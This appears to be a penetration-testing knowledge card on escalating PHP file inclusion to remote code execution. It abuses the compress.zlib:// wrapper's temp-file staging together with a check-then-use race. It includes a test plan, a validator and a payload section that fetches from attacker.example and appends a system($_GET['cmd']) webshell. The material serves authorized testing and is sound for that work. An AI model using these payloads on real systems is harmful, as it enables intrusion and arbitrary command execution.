# LFI2RCE via compress.zlib + PHP_STREAM_PREFER_STDIO

`pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-inclusion/lfi2rce-via-compress.zlib-+-php_stream_prefer_studio-+-path-disclosure.md)

> Wrapping a remote HTTP URL in compress.zlib:// forces PHP to stage the raw HTTP body in a named temp file; a path-disclosure + check-then-use race lets an attacker swap in raw PHP and have an LFI include execute it.

## Fire when you see (fingerprints)
- User controls a complete filename passed to a filesystem function (no forcibly-appended suffix)
- allow_url_fopen=On (needed for nested http://); allow_url_include NOT required
- zlib extension present
- LFI sink able to include from the PHP temp directory
- check-then-use pattern: file_get_contents($path) then include($path)
- Path-disclosure primitive revealing live temp file (php-prefixed name) + TMPDIR leak / directory listing oracle
- Multiple PHP workers available


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a filesystem/include sink takes a COMPLETE user-controlled filename with no forcibly-appended suffix (a suffix would break the nested URL) · *expect:* a wrapper string (e.g. `php://filter/...`) is accepted intact — behavior change or an error naming the wrapper, not a 404 on a mangled path · *→* pass: P1 · fail: suffix-broken or identifier-mapped, class not present, stop.
- [P0.2] controlled target, low volume; proxy on; stand up your own attacker HTTP endpoint (see Tools/Payloads); baseline the sink against a known local file.

**P1 · Surface mapping**
- [P1.1] locate the check-then-use pair — `file_get_contents($path)` (or similar validation read) followed by `include($path)` on the same user-controlled filename. One line per sink.
- [P1.2] locate the path-disclosure + filename oracle: a TMPDIR leak plus a directory listing / glob / error that exposes the random `php<random>` temp name (dir-only is NOT enough).

**P2 · Detection probes**
- [P2.1] *do:* request `compress.zlib://http://<your-oob>/canary` through the sink · *expect:* an HTTP hit at your endpoint = nested `http://` fetch through the zlib wrapper works (`allow_url_fopen=On`, zlib present) · *→* pass: P2.2 · fail: wrapper/fetch gated, class likely dead.
- [P2.2] *do:* trigger the path-disclosure primitive while a zlib fetch is in flight · *expect:* a concrete `/.../php<random>` temp path in the response = live backing-file name oracle · *→* pass: P3 · fail: no exact name recoverable, technique not viable.

**P3 · Confirmation**
- [P3.1] *do:* from your endpoint send valid headers + large `Content-Length` + the benign `SAFE\n` prefix and keep the socket open (see Payloads), then include the disclosed temp path ONCE · *expect:* the include returns the benign prefix = the seekability backing temp file exists and is includable from the sink (staging + include path proven, race not yet attempted) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* run the check-then-use race (see Exploitation sequence) — hold A open so `file_get_contents` validation sees only `SAFE\n`, then append RAW `<?php echo '<nonce>'; ?>` bytes through A's socket (raw PHP, NOT a gzip member; a unique benign nonce, NOT a destructive command) so B's `include_once` executes the changed file · *expect:* the nonce in B's response = arbitrary PHP executed = RCE · floor: 1–2 workers only, no sustained worker starvation, operator-fires, one shot · *→* P5.

**P5 · Escalation & chaining**
- [P5.1] RCE ceiling: run a single benign command (`id`/`whoami`) once to prove exec, then STOP — no persistence, no second command; full host compromise is the honest ceiling but is not exercised.
- [P5.2] if the race can't be won safely (single worker, output buffering, no exact path, open_basedir/container), pivot to the sibling primitive the target actually exposes — ref Related: `lfi2rce-via-phpinfo`, `lfi2rce-via-temp-file-uploads`, `lfi2rce-via-eternal-waiting`.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline include of the `SAFE\n` prefix vs post-append include showing the nonce; the disclosed `php<random>` path; raw attacker-endpoint log + raw req/resp of A and B + HAR; run the 8-gate; severity = RCE only if the nonce actually executed, else report the demonstrated ceiling (LFI + credible-but-unwon race) — not imagined RCE.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; map each documented failure case hit (compressed-not-raw, no exact path, single worker, payload too early/late, premature EOF, buffering, open_basedir) to a first-class blocked-by-control refutation.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a UNIQUE benign nonce from raw `<?php echo '<nonce>'; ?>` bytes — appended through request A's held socket AFTER `file_get_contents` saw only `SAFE\n` — appears in request B's `include_once` response = arbitrary PHP executed. A unique-token OOB callback from a benign `<?php` is an equal first-class signal (blind). Staging sub-signal FIRST: the `SAFE\n` prefix returned from the disclosed `php<random>` temp path proves the backing file exists and is includable, before the race is attempted.
- **Success shapes:** the nonce echoed in-band, OR the OOB token, OR a single `id`→`uid=` run once. Appended bytes must be RAW PHP, not a second gzip member. A loss that maps to a DOCUMENTED failure case (compressed-not-raw · no exact path · single worker · `<?` present at check/too-early · benign already parsed/too-late · premature EOF/bad framing · output buffering · `open_basedir`/container/split-FS) is a blocked-by-control refutation, NOT a clean negative.
- **Benign proof (floor):** one nonce OR one read-only command, one shot, 1–2 workers only — no sustained worker starvation, operator-fired, stop at proof (no persistence, no second command).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: nonce/OOB actually fired = Critical (arbitrary PHP as the web-server account); race NOT won = demonstrated ceiling is LFI + a credible-but-unwon race (High at most), never imagined RCE. Precondition: `allow_url_fopen=On` + zlib + exact-path oracle + check-then-use window + ≥2 workers.
- **Fallback:** clean deterministic oracle (unique nonce echo / OOB token); no judge needed.

**Dedup:** per-input · key = the include-sink route-template + its check-then-use pair (each sink = its own finding; a documented failure-case block is a first-class refute-here) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm filesystem function accepts full user-controlled wrapper string without suffix breaking the URL
- Confirm allow_url_fopen and zlib wrapper reachability
- Find a path/TMPDIR disclosure plus a listing/glob/filename oracle exposing the random php... suffix


## Exploitation
- file_get_contents("compress.zlib://http://attacker.example/payload") causes php_stream_gzopen() to open inner HTTP stream with STREAM_MUST_SEEK|STREAM_WILL_CAST
- Non-seekable HTTP stream -> PHP picks PHP_STREAM_PREFER_STDIO -> php_stream_fopen_tmpfile() creates a real temp file and copies raw HTTP body into it before zlib reads
- Race (hxp 36C3 includer): Req A sends valid headers + large Content-Length, only benign prefix (SAFE), keeps socket open; disclose temp dir + exact php... filename; Req B includes literal temp path (validation sees benign prefix); append raw <?php system($_GET["cmd"]); ?> through A's open socket; win so B's include_once executes changed file
- Bytes appended must be RAW PHP bytes, not another gzip member (include reads raw body, not re-decompressed)


## Escalation
- Arbitrary PHP execution -> RCE (system($_GET["cmd"]))


## Bypasses
- Large declared Content-Length is a sync primitive preventing PHP from seeing EOF after the safe prefix
- Compression wrapper not gated by allow_url_fopen, but nested http:// fetch is; allow_url_include avoided because remote URL read by file_get_contents and include targets a local path


## Payloads
```
file_get_contents("compress.zlib://http://attacker.example/payload")
Attacker HTTP: HTTP/1.1 200 OK\r\nContent-Length: 100000\r\nConnection: close\r\n\r\nSAFE\n then later conn.sendall(b'<?php system($_GET["cmd"]); ?>')
```


## Tools
- python (attacker HTTP endpoint)


## Notes
- Failure cases: compressed instead of raw bytes; no exact path disclosure; single PHP worker starvation; payload sent too early (<? present at check) or too late (benign already parsed); premature EOF/bad framing removes temp file; proxy/output buffering defeats sync; open_basedir/container/different worker FS
- If only plain LFI, use phpinfo temp uploads, temp-file upload races, or eternal-waiting techniques instead


## Related
- lfi2rce-via-phpinfo.md
- lfi2rce-via-temp-file-uploads.md
- lfi2rce-via-eternal-waiting.md
- hxp 36C3 includer
- Barb'hack 2022 universal LFI RCE
